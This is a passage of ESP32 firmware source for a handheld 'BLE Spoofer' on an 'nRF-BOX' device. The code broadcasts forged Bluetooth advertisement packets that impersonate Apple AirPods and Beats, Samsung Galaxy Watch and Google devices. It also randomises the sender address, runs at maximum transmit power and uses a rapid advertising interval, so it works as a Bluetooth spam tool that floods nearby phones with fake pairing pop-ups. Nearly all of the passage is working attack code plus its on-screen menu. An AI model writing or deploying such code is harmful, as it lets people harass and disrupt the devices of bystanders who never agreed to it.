  const uint8_t GOOGLE_ADV_TEMPLATE[GOOGLE_ADV_SIZE] = {
    0x03, 0x03, 0x2C, 0xFE,
    0x06, 0x16, 0x2C, 0xFE, 0x00, 0xB7, 0x27,
    0x02, 0x0A, 0x00
  };

  bool generateSamsungAdvPacket(uint8_t modelIndex, BLEAdvertisementData& advData) {
    if (modelIndex >= samsungModelCount) return false;
    uint8_t advDataRaw[SAMSUNG_ADV_SIZE];
    memcpy(advDataRaw, SAMSUNG_ADV_TEMPLATE, SAMSUNG_ADV_SIZE);
    advDataRaw[SAMSUNG_ADV_SIZE - 1] = samsungModels[modelIndex].value;
    advData.addData((char *)advDataRaw, SAMSUNG_ADV_SIZE);
    return true;
  }

  bool generateGoogleAdvPacket(BLEAdvertisementData& advData) {
    uint8_t advDataRaw[GOOGLE_ADV_SIZE];
    memcpy(advDataRaw, GOOGLE_ADV_TEMPLATE, GOOGLE_ADV_SIZE);
    advDataRaw[GOOGLE_ADV_SIZE - 1] = (uint8_t)(random(121) - 100);
    advData.addData((char *)advDataRaw, GOOGLE_ADV_SIZE);
    return true;
  }

  BLEAdvertisementData getAdvertisementData() {
    BLEAdvertisementData oAdvertisementData = BLEAdvertisementData();
    if (deviceType <= 17) {
      oAdvertisementData.addData((char *)DEVICES[device_index], 31);
    } else if (deviceType <= 20) {
      uint8_t samsungIndex = deviceType - 18;
      generateSamsungAdvPacket(samsungIndex, oAdvertisementData);
    } else {
      generateGoogleAdvPacket(oAdvertisementData);
    }
    switch (advType) {
      case 1: pAdvertising->setAdvertisementType(BLE_GAP_CONN_MODE_UND); break;
      case 2: pAdvertising->setAdvertisementType(BLE_GAP_CONN_MODE_DIR); break;
      case 3: pAdvertising->setAdvertisementType(BLE_GAP_CONN_MODE_NON); break;
      case 4: pAdvertising->setAdvertisementType(BLE_GAP_CONN_MODE_NON); break;
      case 5: pAdvertising->setAdvertisementType(BLE_GAP_CONN_MODE_DIR); break;
    }
    return oAdvertisementData;
  }

  static const char* familyName() {
    if (deviceType <= 17) return "Apple";
    if (deviceType <= 20) return "Samsung";
    return "Google";
  }

  static void familyIndex(int* outIdx, int* outTotal) {
    if (deviceType <= 17) {
      *outIdx = deviceType;
      *outTotal = 17;
    } else if (deviceType <= 20) {
      *outIdx = deviceType - 17;
      *outTotal = 3;
    } else {
      *outIdx = 1;
      *outTotal = 1;
    }
  }

  static void truncateToWidth(char* buf, size_t bufLen, int maxPx) {
    if (!buf || bufLen == 0) return;
    buf[bufLen - 1] = '\0';
    while (buf[0] && u8g2.getUTF8Width(buf) > maxPx) {
      size_t n = strlen(buf);
      if (n <= 2) {
        buf[0] = '\0';
        break;
      }
      buf[n - 1] = '\0';
      if (n >= 3) {
        buf[n - 2] = '.';
        buf[n - 3] = '.';
      }
    }
  }

  void updateDisplay() {
    u8g2.clearBuffer();
    uiResetChrome();

    const char* headRight = isAdvertising ? "LIVE" : "IDLE";
    drawScreenHeader("BLE Spoofer", headRight);


    char hero[24];
    strncpy(hero, deviceNames[deviceType - 1], sizeof(hero) - 1);
    hero[sizeof(hero) - 1] = '\0';
    u8g2.setFont(u8g2_font_6x10_tf);
    truncateToWidth(hero, sizeof(hero), UI_W - 10);
    u8g2.drawStr((UI_W - u8g2.getUTF8Width(hero)) / 2, UI_CONTENT_TOP + 14, hero);


    int famIdx = 1, famTotal = 1;
    familyIndex(&famIdx, &famTotal);
    char meta[36];
    snprintf(meta, sizeof(meta), "%s  %d/%d  %s",
             familyName(), famIdx, famTotal, advTypes[advType - 1]);
    u8g2.setFont(u8g2_font_5x7_tf);
    truncateToWidth(meta, sizeof(meta), UI_W - 8);
    u8g2.drawStr((UI_W - u8g2.getUTF8Width(meta)) / 2, UI_CONTENT_TOP + 26, meta);


    const int badgeY = UI_CONTENT_TOP + 32;
    const int badgeH = 12;
    const int badgeTextMaxW = UI_W - 16;
    char badge[24];
    if (isAdvertising) {
      u8g2.drawBox(2, badgeY, UI_W - 4, badgeH);
      u8g2.setDrawColor(0);
      strncpy(badge, "BROADCASTING", sizeof(badge) - 1);
      badge[sizeof(badge) - 1] = '\0';
      truncateToWidth(badge, sizeof(badge), badgeTextMaxW);
      u8g2.drawStr((UI_W - u8g2.getUTF8Width(badge)) / 2, badgeY + 9, badge);
      u8g2.setDrawColor(1);
    } else {
      u8g2.drawFrame(2, badgeY, UI_W - 4, badgeH);
      strncpy(badge, "IDLE", sizeof(badge) - 1);
      badge[sizeof(badge) - 1] = '\0';
      u8g2.drawStr((UI_W - u8g2.getUTF8Width(badge)) / 2, badgeY + 9, badge);
    }

    u8g2.drawHLine(4, UI_CONTENT_TOP + 48, UI_W - 8);


    char deviceVal[16];
    strncpy(deviceVal, deviceNames[deviceType - 1], sizeof(deviceVal) - 1);
    deviceVal[sizeof(deviceVal) - 1] = '\0';
    u8g2.setFont(u8g2_font_6x10_tf);
    truncateToWidth(deviceVal, sizeof(deviceVal), 70);

    char advState[8];
    snprintf(advState, sizeof(advState), "%s", isAdvertising ? "ON" : "OFF");
    const char* values[] = { deviceVal, advTypes[advType - 1], advState };

    for (int i = 0; i < menuSize; i++) {
      drawOptionRow(UI_CONTENT_TOP + 62 + i * 16, menuIndex == i, menuItems[i], values[i]);
    }

    const char* footer =
        (menuIndex == 0) ? "L/R device  UP/DN move" :
        (menuIndex == 1) ? "L/R ADV type UP/DN move" :
                           "SEL/L/R toggle ADV";
    drawScreenFooter(footer);
    displayFlush();
  }

  void Airpods() { device_index = 0; }
  void Airpods_pro() { device_index = 1; }
  void Airpods_Max() { device_index = 2; }
  void Airpods_Gen_2() { device_index = 3; }
  void Airpods_Gen_3() { device_index = 4; }
  void Airpods_Pro_Gen_2() { device_index = 5; }
  void Power_Beats() { device_index = 6; }
  void Power_Beats_Pro() { device_index = 7; }
  void Beats_Solo_Pro() { device_index = 8; }
  void Beats_Studio_Buds() { device_index = 9; }
  void Beats_Flex() { device_index = 10; }
  void Beats_X() { device_index = 11; }
  void Beats_Solo_3() { device_index = 12; }
  void Beats_Studio_3() { device_index = 13; }
  void Beats_Studio_Pro() { device_index = 14; }
  void Beats_Fit_Pro() { device_index = 15; }
  void Beats_Studio_Buds_Plus() { device_index = 16; }
  void Galaxy_Watch_4() { device_index = 0; }
  void Galaxy_Watch_5() { device_index = 1; }
  void Galaxy_Watch_6() { device_index = 2; }
  void Google_Smart_Ctrl() { device_index = 0; }

  void setAdvertisingData() {
    switch (deviceType) {
      case 1: Airpods(); break;
      case 2: Airpods_pro(); break;
      case 3: Airpods_Max(); break;
      case 4: Airpods_Gen_2(); break;
      case 5: Airpods_Gen_3(); break;
      case 6: Airpods_Pro_Gen_2(); break;
      case 7: Power_Beats(); break;
      case 8: Power_Beats_Pro(); break;
      case 9: Beats_Solo_Pro(); break;
      case 10: Beats_Studio_Buds(); break;
      case 11: Beats_Flex(); break;
      case 12: Beats_X(); break;
      case 13: Beats_Solo_3(); break;
      case 14: Beats_Studio_3(); break;
      case 15: Beats_Studio_Pro(); break;
      case 16: Beats_Fit_Pro(); break;
      case 17: Beats_Studio_Buds_Plus(); break;
      case 18: Galaxy_Watch_4(); break;
      case 19: Galaxy_Watch_5(); break;
      case 20: Galaxy_Watch_6(); break;
      case 21: Google_Smart_Ctrl(); break;
      default: Airpods(); break;
    }
  }

  void toggleAdvertising() {
    isAdvertising = !isAdvertising;

    if (!isAdvertising) {
      pAdvertising->stop();
    } else {
      esp_bd_addr_t dummy_addr = {0x00};
      for (int i = 0; i < 6; i++) {
        dummy_addr[i] = random(256);
        if (i == 0) dummy_addr[i] |= 0xC0;
      }
      BLEAdvertisementData oAdvertisementData = getAdvertisementData();
      setBleRandomAddress(pAdvertising, dummy_addr);
      pAdvertising->addServiceUUID(devices_uuid.c_str());
      pAdvertising->setAdvertisementData(oAdvertisementData);
      pAdvertising->setMinInterval(0x20);
      pAdvertising->setMaxInterval(0x20);
      pAdvertising->setMinPreferred(0x20);
      pAdvertising->setMaxPreferred(0x20);
      pAdvertising->start();
    }
    updateDisplay();
  }

  void changeDeviceTypeNext() {
    deviceType = (deviceType % deviceCount) + 1;
    setAdvertisingData();
    updateDisplay();
  }

  void changeDeviceTypePrev() {
    deviceType = (deviceType - 2 + deviceCount) % deviceCount + 1;
    setAdvertisingData();
    updateDisplay();
  }

  void changeAdvTypeNext() {
    advType = (advType % advTypeCount) + 1;
    updateDisplay();
  }

  void changeAdvTypePrev() {
    advType = (advType - 2 + advTypeCount) % advTypeCount + 1;
    updateDisplay();
  }

  void navigateUp() {
    menuIndex = (menuIndex - 1 + menuSize) % menuSize;
    Serial.println("Navigate Up: menuIndex=" + String(menuIndex));
    updateDisplay();
  }

  void navigateDown() {
    menuIndex = (menuIndex + 1) % menuSize;
    Serial.println("Navigate Down: menuIndex=" + String(menuIndex));
    updateDisplay();
  }

  void changeOptionRight() {
    if (menuIndex == 0) changeDeviceTypeNext();
    else if (menuIndex == 1) changeAdvTypeNext();
    else toggleAdvertising();
  }

  void changeOptionLeft() {
    if (menuIndex == 0) changeDeviceTypePrev();
    else if (menuIndex == 1) changeAdvTypePrev();
    else toggleAdvertising();
  }

  void spooferSetup() {
    randomSeed(analogRead(0));
    uiButtonsBegin();

    BLEDevice::init("nRF-BOX");
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);
    BLEServer *pServer = BLEDevice::createServer();
    pAdvertising = pServer->getAdvertising();
    esp_bd_addr_t null_addr = {0xFE, 0xED, 0xC0, 0xFF, 0xEE, 0x69};
    setBleRandomAddress(pAdvertising, null_addr);

    updateDisplay();
    setNeoPixelColour("null");
  }

  void spooferLoop() {

    if (uiButtonEdge(BUTTON_UP_PIN)) navigateUp();
    else if (uiButtonEdge(BUTTON_DOWN_PIN)) navigateDown();
    else if (uiButtonEdge(BTN_PIN_RIGHT)) changeOptionRight();
    else if (uiButtonEdge(BTN_PIN_LEFT)) changeOptionLeft();
    else if (uiButtonEdge(BUTTON_SELECT_PIN)) toggleAdvertising();
    delay(10);

    const char* color = "0";
    if (isAdvertising) {
      if (deviceType <= 17) color = "red";
      else if (deviceType <= 20) color = "purple";
      else color = "orange";
    } else {
      color = "null";
    }
    setNeoPixelColour(color);
  }
}
